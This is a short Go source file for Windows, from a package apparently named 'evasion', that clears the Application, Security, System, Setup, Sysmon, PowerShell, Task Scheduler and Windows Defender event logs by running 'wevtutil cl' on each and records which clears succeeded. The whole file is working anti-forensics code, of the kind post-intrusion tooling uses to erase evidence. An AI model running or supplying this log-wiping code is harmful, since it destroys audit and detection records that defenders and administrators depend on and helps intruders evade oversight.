//go:build windows

package evasion

import (
	"context"
	"os/exec"
	"strings"
)

// defaultEventLogs are cleared by wevtutil when CleanOptions.EventLogs is set.
var defaultEventLogs = []string{
	"Application", "Security", "System", "Setup",
	"Microsoft-Windows-Sysmon/Operational",
	"Microsoft-Windows-PowerShell/Operational",
	"Microsoft-Windows-TaskScheduler/Operational",
	"Microsoft-Windows-Windows Defender/Operational",
}

func platformClean(ctx context.Context, o CleanOptions) ([]string, map[string]string) {
	if !o.EventLogs {
		return nil, nil
	}
	var actions []string
	errs := map[string]string{}
	for _, name := range defaultEventLogs {
		out, err := exec.CommandContext(ctx, "wevtutil.exe", "cl", name).CombinedOutput()
		if err != nil {
			errs["wevtutil:"+name] = strings.TrimSpace(string(out)) + ": " + err.Error()
			continue
		}
		actions = append(actions, "wevtutil cl "+name)
	}
	return actions, errs
}
